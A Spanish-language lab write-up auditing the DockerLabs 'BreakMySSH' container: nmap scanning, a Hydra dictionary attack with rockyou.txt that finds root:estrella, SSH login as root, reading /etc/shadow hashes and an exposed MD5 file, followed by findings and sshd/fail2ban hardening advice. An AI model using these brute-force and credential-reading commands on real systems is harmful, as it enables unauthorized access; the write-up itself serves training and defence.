# Writeup — Auditoría de seguridad **BreakMySSH** (DockerLabs)

> **Laboratorio:** BreakMySSH — DockerLabs (dificultad: Muy Fácil)
> **Objetivo:** `172.17.0.2`
> **Máquina atacante:** Kali Linux (interfaz `docker0`: `172.17.0.1`; interfaz `eth0`: `192.168.66.130`)
> **Fecha de la auditoría:** 23 de diciembre de 2026
> **Autor:** chifay
> **Alcance y autorización:** máquina de laboratorio propia y desplegada localmente en Docker. Las pruebas se limitaron al contenedor objetivo `172.17.0.2`.
> **Resultado:** **Compromiso total** — acceso remoto como `root` mediante fuerza bruta SSH con Hydra (`root:estrella`).

---

## 1. Resumen ejecutivo

La única máquina expuesta en la red del laboratorio es un contenedor Debian 9 que publica un servidor **OpenSSH 7.7** en el puerto **22/tcp**. La configuración del servicio permite el acceso directo de `root` mediante contraseña y no aplica ningún control de bloqueo o limitación de intentos.

Aprovechando esta combinación, se realizó un ataque de diccionario con **Hydra v9.9** usando el diccionario `rockyou.txt`. La contraseña de `root` (`estrella`) se encontraba en la **línea 104** del diccionario y fue descubierta en unos **2 segundos**, lo que permitió autenticarse por SSH como `root` y obtener control total del sistema (`uid=0(root)`).

Como validación adicional, dentro del contenedor se localizó `/opt/.hash`, un archivo legible por todos los usuarios locales que contiene `MD5("estrella")`, y se confirmó que `sshd` tenía `PermitRootLogin yes`, `PasswordAuthentication yes` y `MaxAuthTries 6`.

**Riesgo global: Crítico.**

| ID | Hallazgo | Severidad | Evidencia |
|----|----------|-----------|-----------|
| F-01 | Credenciales débiles de `root` (`root:estrella`) permiten acceso remoto por SSH. Contraseña presente en `rockyou.txt` (línea 104). | **Crítica** (CVSS 3.1 estimado: 9.8 · `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) | 01, 03, 04 |
| F-02 | `sshd` permite inicio de sesión de `root` y autenticación por contraseña (`PermitRootLogin yes`; `PasswordAuthentication yes`). | **Alta** | 04, 06 |
| F-03 | Software obsoleto: Debian 9 (fin de soporte) y OpenSSH 7.7 (2018). El propio cliente SSH advierte de carencias criptográficas de la versión. | **Media** | 02, 04 |
| F-04 | Exposición de un hash MD5 sin sal de la contraseña de `root` en `/opt/.hash`, legible por cualquier usuario local. | **Media** | 05 |
| F-05 | Ausencia de protección frente a fuerza bruta (sin fail2ban, rate-limit ni bloqueo de cuenta; `MaxAuthTries 6`). | **Alta** | 03, 06 |

### Cadena de ataque

```text
Nmap (reconocimiento)  →  22/tcp · OpenSSH 7.7 · Debian 9
        ↓
Hydra + rockyou.txt    →  root : estrella   (2 segundos, línea 104)
        ↓
ssh root@172.17.0.2    →  uid=0(root) · hostname 210fd1c7ff3e
        ↓
Post-explotación       →  /opt/.hash = MD5("estrella") · PermitRootLogin yes
```

---

## 2. Reconocimiento

### 2.1 Comprobación de conectividad y escaneo de puertos

```bash
ping -c 2 172.17.0.2
nmap -p- --open -T4 -Pn --min-rate 5000 172.17.0.2
```

Salida (resumen):

```text
PING 172.17.0.2 (172.17.0.2) 56(84) bytes of data.
64 bytes from 172.17.0.2: icmp_seq=1 ttl=64 time=0.059 ms
64 bytes from 172.17.0.2: icmp_seq=2 ttl=64 time=0.086 ms
2 packets transmitted, 2 received, 0% packet loss

Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-23 10:15 -0600
Nmap scan report for 172.17.0.2
Host is up (0.000021s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
MAC Address: 2A:6D:9C:2E:30:57 (Unknown)

Nmap done: 1 IP address (1 host up) scanned in 6.77 seconds
```

![Reconocimiento de red y escaneo completo de puertos](evidencias/01_reconocimiento_puertos.png)

**Análisis:** el objetivo está activo y solo expone el puerto **22/tcp** (SSH); los 65.534 puertos restantes aparecen cerrados. La superficie de ataque se reduce a un único servicio, pero se trata del servicio de administración remota.

### 2.2 Detección de versión y huellas del servicio

```bash
nmap -sCV -p22 -Pn 172.17.0.2
```

Salida:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.7 (protocol 2.0)
| ssh-hostkey:
|   2048 1a:cb:5e:a3:3d:d1:da:c0:ed:2a:61:7f:73:79:46:ce (RSA)
|   256 54:9e:53:23:57:fc:60:1e:c0:41:cb:f3:85:32:01:fc (ECDSA)
|_  256 4b:15:7e:7b:b3:07:54:3d:74:ad:e0:94:78:0c:94:93 (ED25519)
MAC Address: 2A:6D:9C:2E:30:57 (Unknown)

Service detection performed.
Nmap done: 1 IP address (1 host up) scanned in 0.90 seconds
```

![Detección de servicio y versión SSH](evidencias/02_deteccion_servicio_ssh.png)

**Análisis:**

- El banner identifica **OpenSSH 7.7 (protocol 2.0)**, versión publicada en 2018 y afectada por vulnerabilidades conocidas posteriores (por ejemplo, enumeración de usuarios CVE-2018-15473). El propio cliente SSH moderno de Kali muestra una advertencia al conectar por la ausencia de algoritmos de intercambio post-cuántico (ver captura 04).
- El contenedor subyacente es **Debian GNU/Linux 9 (stretch)**, sin soporte del proveedor.
- No se observan otros servicios (web, bases de datos, etc.); el único punto de entrada es SSH.
- El vector lógico a probar es la autenticación por contraseña frente a un servicio sin protección aparente contra intentos repetidos.

---

## 3. Fuerza bruta de credenciales SSH con Hydra

### 3.1 Diccionario y ejecución

Se utilizó el diccionario `rockyou.txt` incluido en Kali (`/usr/share/wordlists/rockyou.txt`, 134 MB).

```bash
ls -lh /usr/share/wordlists/rockyou.txt
hydra -l root -P /usr/share/wordlists/rockyou.txt -t 4 -o hydra_resultado.txt ssh://172.17.0.2
```

Salida relevante:

```text
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-23 10:18:51
[DATA] max 4 tasks per 1 server, overall 4 tasks, 14344399 login tries (l:1/p:14344399), ~3586100 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: root   password: estrella
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-23 10:18:53
```

El resultado se guardó en `hydra_resultado.txt` y se verificó la posición de la contraseña dentro del diccionario:

```bash
cat hydra_resultado.txt
grep -n -m1 -x 'estrella' /usr/share/wordlists/rockyou.txt
# 104:estrella
```

![Hydra encuentra la contraseña de root en el diccionario rockyou](evidencias/03_hydra_fuerza_bruta.png)

**Análisis:**

- **Credenciales comprometidas:** `root` / `estrella`.
- El ataque se completó en **2 segundos** (10:18:51 → 10:18:53) con solo 4 tareas paralelas (`-t 4`).
- La contraseña ocupa la **posición 104** de `rockyou.txt`: es una palabra común en español, sin complejidad, sin dígitos ni símbolos y directamente presente en diccionarios públicos.
- El servidor aceptó los intentos fallidos sin bloquear la cuenta, retrasar la respuesta ni expulsar la IP atacante, lo que hizo viable el ataque.
- Fichero de evidencia generado por Hydra: [`evidencias/hydra_resultado.txt`](evidencias/hydra_resultado.txt).

```text
# Hydra v9.9 run at 2026-12-23 10:18:52 on 172.17.0.2 ssh (hydra -l root -P /usr/share/wordlists/rockyou.txt -t 4 -o hydra_resultado.txt ssh://172.17.0.2)
[22][ssh] host: 172.17.0.2   login: root   password: estrella
```

---

## 4. Acceso remoto y validación

Con la contraseña obtenida se inició sesión interactiva por SSH:

```bash
ssh root@172.17.0.2
```

Secuencia de autenticación:

```text
The authenticity of host '172.17.0.2 (172.17.0.2)' can't be established.
ED25519 key fingerprint is SHA256:U6y+etRI+fVmMxDTwFTSDrZCoIl2xG/Ur/6R0cQMamQ
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '172.17.0.2' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
root@172.17.0.2's password:          (estrella, no se muestra al teclear)

root@210fd1c7ff3e:~# id
uid=0(root) gid=0(root) groups=0(root)
root@210fd1c7ff3e:~# hostname -I
172.17.0.2
```

![Acceso SSH como root y validación de privilegios](evidencias/04_acceso_ssh_root.png)

**Análisis:**

- La autenticación como `root` se completa correctamente y el prompt remoto pasa a ser `root@210fd1c7ff3e:~#` (el hostname corresponde al ID del contenedor).
- `id` confirma privilegios máximos: `uid=0(root) gid=0(root) groups=0(root)`.
- El servidor SSH (`OpenSSH 7.7`) emite la advertencia de no usar intercambio de claves post-cuántico, síntoma de su antigüedad. Esto no fue explotado, pero refuerza el hallazgo F-03.
- El acceso se realiza con la cuenta de máximo privilegio directamente, sin necesidad de escalada posterior.
- En las rutas inspeccionadas (`/root`, `/opt`, `/home/lovely`) no se observan ficheros `flag.txt`; el objetivo del laboratorio es el acceso como `root`, validado mediante `id` y el artefacto descrito a continuación.

---

## 5. Post-explotación y evidencia local

### 5.1 Artefacto `/opt/.hash`

```bash
ls -la /root /opt
cat /opt/.hash; echo
echo -n "estrella" | md5sum
```

Salida:

```text
/opt:
total 12
drwxr-xr-x 1 root root 4096 May 11  2024 .
drwxr-xr-x 1 root root 4096 Dec 23 16:09 ..
-rw-r--r-- 1 root root   33 May 11  2024 .hash

/root:
total 20
drwx------ 1 root root 4096 Dec 23 16:18 .
drwxr-xr-x 1 root root 4096 Dec 23 16:09 ..
-rw------- 1 root root  329 Dec 23 16:18 .bash_history
-rw-r--r-- 1 root root  570 Jan 31  2010 .bashrc
-rw-r--r-- 1 root root  148 Aug 17  2015 .profile

root@210fd1c7ff3e:~# cat /opt/.hash; echo
aa87ddc5b4c24406d26ddad771ef44b0

root@210fd1c7ff3e:~# echo -n "estrella" | md5sum
aa87ddc5b4c24406d26ddad771ef44b0  -
```

![Post-explotación: /opt/.hash coincide con MD5 de la contraseña](evidencias/05_postexplotacion_hash.png)

**Análisis:**

- `/opt/.hash` contiene `aa87ddc5b4c24406d26ddad771ef44b0`, que es exactamente **`MD5("estrella")`** sin sal.
- El archivo tiene permisos `-rw-r--r--` (`644`) dentro de `/opt` (`755`), por lo que **cualquier usuario local** (por ejemplo, la cuenta `lovely` observada en el sistema) puede leerlo y atacarlo por fuerza bruta offline. MD5 sin sal es rápido de calcular y vulnerable a tablas rainbow.
- Este hallazgo (F-04) facilita el movimiento lateral vertical desde una cuenta local sin privilegios hacia `root`, independientemente del ataque por red.
- El historial `/root/.bash_history` refleja únicamente los comandos de auditoría de esta sesión.

### 5.2 Configuración efectiva de `sshd` y cuentas locales

```bash
grep -Ev '^\s*(#|$)' /usr/local/etc/sshd_config
/usr/local/sbin/sshd -T | grep -Ei '^(permitrootlogin|passwordauthentication|permitemptypasswords|maxauthtries|port)'
grep -E '^(root|lovely):' /etc/shadow
```

Salida:

```text
AuthorizedKeysFile	.ssh/authorized_keys
Subsystem	sftp	/usr/local/libexec/sftp-server
PermitRootLogin yes

port 22
maxauthtries 6
permitrootlogin yes
passwordauthentication yes
permitemptypasswords no

root:$6$OgeGOs4m$JkB0N14VABxH4Xi8zrq6inP.w/BkYcunMRWC4NCeNvE09cvPma6wy1Hnq0Ix4ZEksYRu8P/RBckzB/lWG9yHl1:19854:0:99999:7:::
lovely:$6$aNq9K4cw$fV9T4ssaP37PqZOUAqQP1Pwb3s6oAyT9UPvV.k8CaN8GXOu2C8ZlP75oYfEqXZEZBIgJm3DgRPGHyuycYX9x60:19854:0:99999:7:::
```

![Configuración de sshd y hashes de /etc/shadow](evidencias/06_configuracion_sshd_shadow.png)

**Análisis:**

- El archivo de configuración solo contiene tres directivas activas: `AuthorizedKeysFile`, `Subsystem sftp` y **`PermitRootLogin yes`**.
- La configuración efectiva (`sshd -T`) confirma:
  - `permitrootlogin yes`: `root` puede autenticarse directamente por SSH.
  - `passwordauthentication yes`: las contraseñas están habilitadas como método de autenticación (valor por defecto al no desactivarse explícitamente).
  - `permitemptypasswords no`: las cuentas sin contraseña no pueden entrar (único control presente).
  - `maxauthtries 6`: no existe bloqueo por número de intentos totales ni por IP; 6 intentos por conexión no suponen freno real para Hydra.
  - `port 22`: puerto estándar, fácilmente descubrible.
- `/etc/shadow` utiliza hashes SHA-512 (`$6$...`) para `root` y `lovely`. La contraseña de `root` ya ha sido comprometida; la cuenta `lovely` dispone de shell `/bin/bash` y debe considerarse en riesgo si reutiliza contraseñas débiles.

---

## 6. Detalle de hallazgos

### F-01 · Credenciales débiles de `root` — **Crítica**

- **Descripción:** la cuenta `root` se protege con la contraseña `estrella`, presente en la línea 104 de `rockyou.txt`. Un atacante con acceso de red al puerto 22 puede obtener acceso de máximo privilegio en segundos mediante fuerza bruta.
- **Impacto:** compromiso total de confidencialidad, integridad y disponibilidad; lectura de `/etc/shadow`, modificación del sistema, persistencia, borrado de evidencias.
- **Evidencia:** capturas 01, 03 y 04; `evidencias/hydra_resultado.txt`.
- **CVSS 3.1 estimado:** 9.8 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`.

### F-02 · Configuración insegura de `sshd` — **Alta**

- **Descripción:** `PermitRootLogin yes` y `PasswordAuthentication yes` habilitan el vector de ataque directo contra `root` con diccionarios.
- **Impacto:** elimina la necesidad de obtener una cuenta sin privilegios y de escalar; amplifica F-01 y F-05.
- **Evidencia:** capturas 04 y 06.

### F-03 · OpenSSH 7.7 y Debian 9 sin soporte — **Media**

- **Descripción:** servicio OpenSSH 7.7 (2018) sobre Debian 9 (fin de soporte en 2022). El cliente SSH de Kali avisa de la falta de intercambio post-cuántico. La versión es vulnerable a CVE conocidas corregidas en versiones posteriores (p. ej., CVE-2018-15473, enumeración de usuarios).
- **Impacto:** exposición a vulnerabilidades conocidas sin parches y debilidades criptográficas; riesgo de explotación adicional no necesaria para el compromiso actual.
- **Evidencia:** capturas 02 y 04.

### F-04 · Hash MD5 sin sal de la contraseña de `root` en `/opt/.hash` — **Media**

- **Descripción:** archivo legible por todos los usuarios locales (`644`) que contiene `MD5("estrella")`.
- **Impacto:** un usuario local sin privilegios (`lovely`) puede obtener la contraseña de `root` offline y escalar privilegios si existen vectores locales o reutilización de credenciales.
- **Evidencia:** captura 05.

### F-05 · Ausencia de controles antibruta — **Alta**

- **Descripción:** no se observan mecanismos de bloqueo, retraso o alerta ante intentos fallidos; `MaxAuthTries 6` no limita intentos sucesivos entre conexiones. Hydra completó el ataque con 4 tareas en 2 segundos.
- **Impacto:** permite fuerza bruta y password spraying sin fricción; también facilita la saturación del servicio.
- **Evidencia:** capturas 03 y 06.

---

## 7. Recomendaciones

### Prioritarias (inmediatas)

1. **Rotar credenciales:** cambiar la contraseña de `root` y de `lovely` por contraseñas largas, únicas y aleatorias (gestor de contraseñas). Invalidar cualquier credencial reutilizada.
2. **Eliminar `/opt/.hash`** y cualquier otro artefacto con hashes o secretos. Nunca almacenar contraseñas, aunque sean hashes MD5, en archivos legibles por todos.
3. **Deshabilitar acceso de `root` por SSH** (`PermitRootLogin no` o `prohibit-password`). Administrar mediante un usuario nominal con `sudo` y principio de mínimo privilegio.
4. **Deshabilitar autenticación por contraseña** (`PasswordAuthentication no`, `KbdInteractiveAuthentication no`) y usar exclusivamente pares de claves SSH con passphrase.
5. **Restringir el origen del puerto 22** a redes o hosts de administración (firewall del host/Docker, VPN o bastión). En un laboratorio aislado, mantener la red Docker sin exposición externa.

### A corto plazo

6. **Protección antibruta:** instalar y configurar `fail2ban` o `sshguard`, aplicar rate-limit con nftables/iptables y reducir `MaxAuthTries` (p. ej., 3), `LoginGraceTime` (20 s) y `MaxStartups`.
7. **Actualizar plataforma:** migrar de Debian 9 a una versión soportada y actualizar OpenSSH a la versión actual de la distribución. Revisar algoritmos KEX, cifrados y MACs heredados.
8. **Endurecer `sshd`:** `AllowUsers`/`AllowGroups`, `PermitEmptyPasswords no`, `UsePAM yes`, `X11Forwarding no`, `AllowAgentForwarding no`, `AllowTcpForwarding no` salvo necesidad justificada.
9. **Registro y monitorización:** centralizar logs de autenticación (`auth.log`/journald), alertar sobre múltiples fallos por IP/usuario y revisar accesos exitosos de `root`.

### Ejemplo de configuración endurecida

```ini
# /etc/ssh/sshd_config.d/99-hardening.conf
# (en este contenedor, el sshd es /usr/local/sbin/sshd y lee /usr/local/etc/sshd_config)
Port 22
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
PubkeyAuthentication yes
PermitEmptyPasswords no
MaxAuthTries 3
LoginGraceTime 20
AllowUsers auditor
X11Forwarding no

# Restringir además el 22/tcp a la red de administración mediante firewall/VPN/bastión.
```

```ini
# /etc/fail2ban/jail.d/sshd.local
[sshd]
enabled = true
port    = ssh
maxretry = 3
bantime  = 1h
findtime = 10m
```

### Verificación tras la remediación

- `ssh root@172.17.0.2` debe rechazar el acceso de `root` y la autenticación por contraseña.
- Repetir `hydra -l root -P /usr/share/wordlists/rockyou.txt -t 4 ssh://172.17.0.2` debe finalizar con **0 contraseñas válidas** y la IP atacante debe ser bloqueada por `fail2ban`.
- Confirmar que `/opt/.hash` ya no existe y que `/etc/shadow` no contiene contraseñas débiles.
- No se aplicaron cambios correctivos durante esta auditoría para preservar la evidencia del laboratorio.

---

## 8. Anexo — Comandos ejecutados

| Fase | Comando | Propósito |
|------|---------|-----------|
| Reconocimiento | `ping -c 2 172.17.0.2` | Verificar conectividad |
| Reconocimiento | `nmap -p- --open -T4 -Pn --min-rate 5000 172.17.0.2` | Descubrir puertos abiertos |
| Reconocimiento | `nmap -sCV -p22 -Pn 172.17.0.2` | Identificar servicio, versión y host keys |
| Fuerza bruta | `ls -lh /usr/share/wordlists/rockyou.txt` | Verificar diccionario |
| Fuerza bruta | `hydra -l root -P /usr/share/wordlists/rockyou.txt -t 4 -o hydra_resultado.txt ssh://172.17.0.2` | Obtener credenciales de `root` |
| Fuerza bruta | `cat hydra_resultado.txt` | Mostrar resultado guardado |
| Fuerza bruta | `grep -n -m1 -x 'estrella' /usr/share/wordlists/rockyou.txt` | Localizar la contraseña en el diccionario (línea 104) |
| Acceso | `ssh root@172.17.0.2` | Iniciar sesión con `root:estrella` |
| Acceso | `id` · `hostname -I` | Confirmar privilegios e IP |
| Post-explotación | `ls -la /root /opt` | Enumerar directorios locales |
| Post-explotación | `cat /opt/.hash; echo` · `echo -n "estrella" \| md5sum` | Comparar hash MD5 con la contraseña |
| Enumeración local | `grep -Ev '^\s*(#\|$)' /usr/local/etc/sshd_config` | Revisar configuración activa de `sshd` |
| Enumeración local | `/usr/local/sbin/sshd -T \| grep -Ei '^(permitrootlogin\|passwordauthentication\|permitemptypasswords\|maxauthtries\|port)'` | Verificar configuración efectiva |
| Enumeración local | `grep -E '^(root\|lovely):' /etc/shadow` | Identificar cuentas y tipos de hash |

---

## 9. Nota sobre la evidencia

Todas las capturas fueron tomadas directamente de una terminal de **Kali Linux** durante la ejecución en vivo de los comandos contra `172.17.0.2`, sin retoques ni edición. Se ordenan cronológicamente según la fase de la auditoría y se almacenan en la carpeta [`evidencias/`](evidencias/):

| Archivo | Contenido |
|---------|-----------|
| `01_reconocimiento_puertos.png` | Ping y escaneo completo de puertos |
| `02_deteccion_servicio_ssh.png` | Detección de OpenSSH 7.7 y host keys |
| `03_hydra_fuerza_bruta.png` | Ataque Hydra, credenciales halladas y posición en rockyou |
| `04_acceso_ssh_root.png` | Login SSH como `root` y verificación con `id` |
| `05_postexplotacion_hash.png` | `/opt/.hash` y comprobación MD5 |
| `06_configuracion_sshd_shadow.png` | Configuración de `sshd` y hashes de `/etc/shadow` |
| `hydra_resultado.txt` | Salida cruda generada por Hydra |
